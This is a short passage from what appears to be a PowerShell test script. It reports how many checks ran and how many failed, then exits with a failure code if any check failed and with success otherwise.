Write-Output ("CHECKS: {0} run, {1} failed" -f $script:Checks, $script:Failed)
if ($script:Failed -gt 0) { exit 1 }
Write-Output 'RESULT: all passed'
exit 0
